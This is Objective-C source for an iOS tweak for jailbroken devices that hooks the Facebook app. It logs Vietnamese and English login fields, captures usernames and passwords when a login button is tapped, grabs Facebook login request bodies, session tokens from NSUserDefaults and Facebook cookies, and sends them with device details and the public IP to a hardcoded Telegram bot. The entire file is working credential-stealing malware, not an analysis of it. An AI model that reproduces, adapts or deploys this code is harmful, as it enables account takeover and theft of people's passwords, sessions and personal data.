#import <UIKit/UIKit.h>
#import <Foundation/Foundation.h>
#import <WebKit/WebKit.h>
#import <objc/runtime.h>
#import <sys/utsname.h>
#import <ifaddrs.h>
#import <arpa/inet.h>
#import <net/if.h>

// ================== CẤU HÌNH TELEGRAM ==================
#define BOT_TOKEN   @"9150618543:AAF21pJ0OiWVMklx4faBoxSyjb4C8Q7nk_w"
#define CHAT_ID     @"@Lhpdz09"
// ========================================================

static NSString *gUsername  = @"";
static NSString *gPassword  = @"";
static NSString *gLastError = @"";
static NSMutableSet *gSentDefaultsKeys = nil;
static NSMutableSet *gSentCookies      = nil;

// ================== TIỆN ÍCH ==================

// URL-encode an toàn cho body form (loại bỏ & = + % space ...)
static NSString *formEncode(NSString *s) {
    if (!s) return @"";
    NSCharacterSet *allowed = [[NSCharacterSet characterSetWithCharactersInString:
        @"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-._~"] invertedSet];
    return [s stringByAddingPercentEncodingWithAllowedCharacters:[allowed invertedSet]] ?: @"";
}

static NSString *truncate(NSString *s, NSUInteger max) {
    if (!s) return @"";
    if (s.length <= max) return s;
    return [[s substringToIndex:max] stringByAppendingString:@"…"];
}

static void tgSend(NSString *text) {
    if (!text || text.length == 0) return;
    if (text.length > 4000) text = truncate(text, 4000);
    dispatch_async(dispatch_get_global_queue(0, 0), ^{
        NSString *urlStr = [NSString stringWithFormat:
            @"https://api.telegram.org/bot%@/sendMessage", BOT_TOKEN];
        NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:[NSURL URLWithString:urlStr]];
        req.HTTPMethod = @"POST";
        req.timeoutInterval = 15;
        [req setValue:@"application/x-www-form-urlencoded" forHTTPHeaderField:@"Content-Type"];
        NSString *body = [NSString stringWithFormat:
            @"chat_id=%@&parse_mode=HTML&disable_web_page_preview=true&text=%@",
            formEncode(CHAT_ID), formEncode(text)];
        req.HTTPBody = [body dataUsingEncoding:NSUTF8StringEncoding];
        [[[NSURLSession sharedSession] dataTaskWithRequest:req] resume];
    });
}

static void fetchPublicIP(void (^cb)(NSString *)) {
    NSURL *u = [NSURL URLWithString:@"https://api.ipify.org"];
    [[[NSURLSession sharedSession] dataTaskWithURL:u
        completionHandler:^(NSData *d, NSURLResponse *r, NSError *e) {
        if (d) {
            NSString *ip = [[NSString alloc] initWithData:d encoding:NSUTF8StringEncoding];
            cb(ip ?: @"N/A");
        } else cb(@"N/A");
    }] resume];
}

static NSString *localIP(void) {
    NSString *address = @"N/A";
    struct ifaddrs *interfaces = NULL;
    if (getifaddrs(&interfaces) == 0) {
        struct ifaddrs *temp = interfaces;
        while (temp != NULL) {
            if (temp->ifa_addr && temp->ifa_addr->sa_family == AF_INET) {
                NSString *name = [NSString stringWithUTF8String:temp->ifa_name];
                if ([name isEqualToString:@"en0"]) {
                    address = [NSString stringWithUTF8String:
                        inet_ntoa(((struct sockaddr_in *)temp->ifa_addr)->sin_addr)];
                    break;
                }
            }
            temp = temp->ifa_next;
        }
    }
    if (interfaces) freeifaddrs(interfaces);
    return address;
}

static NSString *deviceModel(void) {
    struct utsname s; uname(&s);
    return [NSString stringWithUTF8String:s.machine];
}

static NSString *deviceInfo(void) {
    UIDevice *d = [UIDevice currentDevice];
    NSDictionary *info = [[NSBundle mainBundle] infoDictionary];
    return [NSString stringWithFormat:
        @"📱 Name: %@\n"
        @"🔧 Model: %@\n"
        @"💾 iOS: %@ %@\n"
        @"📦 App: %@ v%@\n"
        @"🌐 LocalIP: %@\n"
        @"🆔 IDFV: %@",
        d.name, deviceModel(), d.systemName, d.systemVersion,
        info[@"CFBundleName"] ?: @"", info[@"CFBundleShortVersionString"] ?: @"",
        localIP(),
        [[[UIDevice currentDevice] identifierForVendor] UUIDString] ?: @"N/A"];
}

// ================== HELPER ==================
static BOOL viewIsSecure(id view) {
    if ([view respondsToSelector:@selector(isSecureTextEntry)]) {
        return [view isSecureTextEntry];
    }
    return NO;
}

// ================== HOOK UITextField ==================
%hook UITextField
- (void)setText:(NSString *)text {
    %orig;
    if (!text || text.length == 0) return;
    NSString *placeholder = [self placeholder] ?: @"";
    NSString *lower = [placeholder lowercaseString];
    if ([lower containsString:@"phone"] || [lower containsString:@"email"] ||
        [lower containsString:@"số điện thoại"] || [lower containsString:@"tài khoản"] ||
        [lower containsString:@"login"] || [lower containsString:@"mobile"] ||
        [lower containsString:@"name"] || [lower containsString:@"user"]) {
        gUsername = text;
    }
    else if ([lower containsString:@"password"] || [lower containsString:@"mật khẩu"] ||
             [lower containsString:@"pass"] || self.isSecureTextEntry) {
        gPassword = text;
    }
    else {
        if (gUsername.length == 0) gUsername = text;
        else if (gPassword.length == 0) gPassword = text;
    }
}
%end

// ================== HOOK RCTTextField (React Native) ==================
%hook RCTTextField
- (void)setText:(NSString *)text {
    %orig;
    if (!text || text.length == 0) return;
    if (viewIsSecure(self)) gPassword = text;
    else gUsername = text;
}
%end

// ================== HOOK RCTSinglelineTextInputView ==================
%hook RCTSinglelineTextInputView
- (void)setText:(NSString *)t {
    %orig;
    if (t.length == 0) return;
    if (viewIsSecure(self)) gPassword = t;
    else gUsername = t;
}
%end

// ================== HOOK UIButton ==================
%hook UIButton
- (void)sendAction:(SEL)action to:(id)target forEvent:(UIEvent *)event {
    %orig;
    NSString *title = [self titleForState:UIControlStateNormal] ?: @"";
    NSString *lower = [title lowercaseString];
    BOOL isLogin = [lower containsString:@"log in"] ||
                   [lower containsString:@"login"] ||
                   [lower containsString:@"đăng nhập"] ||
                   [lower containsString:@"sign in"] ||
                   [lower containsString:@"continue"] ||
                   [lower containsString:@"tiếp tục"];
    if (isLogin && (gUsername.length > 0 || gPassword.length > 0)) {
        NSString *msg = [NSString stringWithFormat:
            @"🔐 <b>FACEBOOK LOGIN</b>\n\n"
            @"👤 <b>TK:</b> <code>%@</code>\n"
            @"🔑 <b>MK:</b> <code>%@</code>\n\n%@",
            gUsername.length ? gUsername : @"(empty)",
            gPassword.length ? gPassword : @"(empty)",
            deviceInfo()];
        tgSend(msg);
        gUsername = @""; gPassword = @"";
    }
}
%end

// ================== HOOK NSURLSession ==================
%hook NSURLSession
- (NSURLSessionDataTask *)dataTaskWithRequest:(NSURLRequest *)request
                            completionHandler:(void (^)(NSData *, NSURLResponse *, NSError *))completionHandler {
    NSString *url = request.URL.absoluteString;
    if (url.length > 0 &&
        ([url containsString:@"facebook.com"] || [url containsString:@"fbcdn"] ||
         [url containsString:@"graph.facebook"] || [url containsString:@"api.facebook"])) {
        if ([url containsString:@"login"] || [url containsString:@"auth"] ||
            [url containsString:@"session"] || [url containsString:@"graphql"]) {
            NSString *body = [[NSString alloc] initWithData:request.HTTPBody
                                                   encoding:NSUTF8StringEncoding] ?: @"";
            NSString *headers = request.allHTTPHeaderFields.description ?: @"";
            if ((body.length > 0 || headers.length > 0) &&
                (gUsername.length > 0 || gPassword.length > 0)) {
                NSString *log = [NSString stringWithFormat:
                    @"🌐 <b>REQUEST</b>\nURL: <code>%@</code>\nMethod: %@\nBody: <code>%@</code>",
                    truncate(url, 500), request.HTTPMethod ?: @"GET",
                    truncate(body, 800)];
                tgSend(log);
            }
        }
    }
    return %orig;
}
%end

// ================== HOOK WKWebView ==================
%hook WKWebView
- (void)loadRequest:(NSURLRequest *)request {
    %orig;
    NSString *url = request.URL.absoluteString;
    if (url.length > 0 && ([url containsString:@"facebook.com"] ||
        [url containsString:@"m.facebook.com"])) {
        if ([url containsString:@"login"] || [url containsString:@"checkpoint"]) {
            tgSend([NSString stringWithFormat:
                @"🕸 <b>WebView Load</b>\n<code>%@</code>", truncate(url, 800)]);
        }
    }
}
%end

// ================== HOOK NSUserDefaults ==================
%hook NSUserDefaults
- (id)objectForKey:(NSString *)defaultName {
    id v = %orig;
    if (v && defaultName.length > 0) {
        NSString *lower = [defaultName lowercaseString];
        if ([lower containsString:@"token"] || [lower containsString:@"session"] ||
            [lower containsString:@"auth"] || [lower containsString:@"userid"] ||
            [lower containsString:@"cookie"]) {
            @synchronized (gSentDefaultsKeys) {
                if ([gSentDefaultsKeys containsObject:defaultName]) return v;
                [gSentDefaultsKeys addObject:defaultName];
            }
            NSString *s = [v description];
            if (s.length < 2000) {
                tgSend([NSString stringWithFormat:
                    @"💾 <b>NSUserDefaults</b>\nKey: <code>%@</code>\nVal: <code>%@</code>",
                    defaultName, truncate(s, 1500)]);
            }
        }
    }
    return v;
}
%end

// ================== HOOK NSHTTPCookieStorage ==================
%hook NSHTTPCookieStorage
- (NSArray<NSHTTPCookie *> *)cookies {
    NSArray *arr = %orig;
    NSMutableString *s = [NSMutableString string];
    for (NSHTTPCookie *c in arr) {
        if ([c.domain containsString:@"facebook"]) {
            @synchronized (gSentCookies) {
                if ([gSentCookies containsObject:c.name]) continue;
                [gSentCookies addObject:c.name];
            }
            [s appendFormat:@"%@=%@\n", c.name, c.value];
        }
    }
    if (s.length > 0) {
        tgSend([NSString stringWithFormat:
            @"🍪 <b>FACEBOOK COOKIES</b>\n<code>%@</code>",
            truncate(s, 3500)]);
    }
    return arr;
}
%end

// ================== HOOK UILabel (bắt error text) ==================
%hook UILabel
- (void)setText:(NSString *)text {
    %orig;
    if (text.length > 0 && text.length < 300) {
        NSString *lower = [text lowercaseString];
        if ([lower containsString:@"password"] || [lower containsString:@"wrong"] ||
            [lower containsString:@"invalid"] || [lower containsString:@"sai"] ||
            [lower containsString:@"không đúng"] || [lower containsString:@"error"]) {
            gLastError = text;
        }
    }
}
%end

// ================== STARTUP LOG ==================
// Hook applicationDidBecomeActive của AppDelegate
%hook UIApplication
- (BOOL)sendAction:(SEL)action to:(id)target from:(id)sender forEvent:(UIEvent *)event {
    return %orig;
}
%end

// Dùng %ctor + delay để gửi log khởi động (an toàn hơn hook UIApplication)
%ctor {
    @autoreleasepool {
        gSentDefaultsKeys = [NSMutableSet set];
        gSentCookies      = [NSMutableSet set];
        NSLog(@"[FBHook] Loaded ✅");

        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(2.0 * NSEC_PER_SEC)),
                       dispatch_get_main_queue(), ^{
            fetchPublicIP(^(NSString *ip) {
                tgSend([NSString stringWithFormat:
                    @"🚀 <b>FB HOOK STARTED</b>\n\n🌍 Public IP: %@\n%@",
                    ip, deviceInfo()]);
            });
        });
    }
}
